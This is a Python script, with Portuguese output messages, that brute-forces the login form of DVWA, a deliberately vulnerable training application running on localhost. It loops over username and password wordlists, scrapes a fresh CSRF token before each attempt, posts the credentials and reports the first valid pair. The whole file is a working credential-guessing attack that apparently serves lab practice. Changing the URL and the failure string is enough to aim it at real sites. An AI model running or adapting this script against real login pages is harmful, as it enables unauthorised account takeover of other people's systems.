import sys
import time
import requests
from bs4 import BeautifulSoup

DVWA_URL = "http://127.0.0.1/DVWA"
LOGIN_PATH = "/login.php"
USERLIST = "../wordlists/usuarios.txt"
PASSLIST = "../wordlists/senhas.txt"
DELAY_SECONDS = 1.0


def get_csrf_token(session: requests.Session) -> str:
    resp = session.get(DVWA_URL + LOGIN_PATH)
    soup = BeautifulSoup(resp.text, "html.parser")
    token_input = soup.find("input", {"name": "user_token"})
    if not token_input:
        raise RuntimeError("Não foi possível localizar o user_token. Verifique DVWA_URL.")
    return token_input["value"]

def try_login(session: requests.Session, username: str, password: str) -> bool:
    token = get_csrf_token(session)
    data = {
        "username": username,
        "password": password,
        "Login": "Login",
        "user_token": token,
    }
    resp = session.post(DVWA_URL + LOGIN_PATH, data=data, allow_redirects=True)

    if "Login failed" in resp.text:
        return False
    return True
    

def load_lines(path: str):
    with open(path, "r", encoding="utf-8") as f:
        return [line.strip() for line in f if line.strip()]


def main():
    usuarios = load_lines(USERLIST)
    senhas = load_lines(PASSLIST)

    print(f"[*] Alvo: {DVWA_URL}{LOGIN_PATH}")
    print(f"[*] Testando {len(usuarios)} usuários x {len(senhas)} senhas "
          f"({len(usuarios) * len(senhas)} combinações)\n")

    for usuario in usuarios:
        session = requests.Session()
        for senha in senhas:
            try:
                sucesso = try_login(session, usuario, senha)
            except Exception as e:
                print(f"[!] Erro ao testar {usuario}:{senha} -> {e}")
                continue

            status = "SUCESSO" if sucesso else "falhou"
            print(f"[{status}] usuário='{usuario}' senha='{senha}'")

            if sucesso:
                print(f"\n[+] Credenciais válidas encontradas: {usuario}:{senha}")
                sys.exit(0)

            time.sleep(DELAY_SECONDS)

    print("\n[-] Nenhuma combinação válida encontrada na wordlist testada.")


if __name__ == "__main__":
    main()
